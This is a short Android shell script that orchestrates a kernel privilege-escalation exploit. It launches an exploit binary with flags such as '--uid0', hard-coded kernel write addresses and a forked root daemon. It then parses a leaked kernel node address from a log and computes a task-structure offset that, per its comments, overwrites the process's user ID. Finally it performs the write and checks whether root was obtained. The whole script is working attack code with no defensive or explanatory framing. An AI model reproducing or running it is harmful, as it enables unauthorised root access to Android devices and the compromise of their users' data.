#!/system/bin/sh
# Same-invocation chain with the offset that demonstrably flipped getuid before
# (task+0x640).  Everything happens inside this one shell so no other task
# appears between the leak and the store.
NS=y7se
D=/data/local/tmp
cd $D || exit 1
rm -f wi.log
setprop debug.$NS.cmd -
setprop debug.$NS.meta -
setprop debug.$NS.daemon -
nohup ./g4y7s_w32 --keeper --uid0 --ns $NS --act --fork-after 1200 \
      --wptr 0xffffff8009dfc250 0xffffff8009eaa630 --log $D/wi.log \
      >/dev/null 2>&1 &
sleep 40
node=$(grep -o 'node=0x[0-9a-f]*' wi.log | tail -1 | cut -d= -f2)
echo "node=$node"
[ -z "$node" ] && { echo "FAIL no-node"; exit 2; }
L=$(printf '0x%x' $((node - 0x508 + 0x640)))
echo "L=$L"
./g4y7s_w32 --wptr 0xfffffff609c2dc00 "$L" --raw 2>&1 | grep -E 'trigger rc' | tail -1
sleep 4
echo "daemon=$(getprop debug.$NS.daemon)"
grep -E 'after .* ticks' wi.log | tail -1
echo "id=$(getprop debug.$NS.meta)"
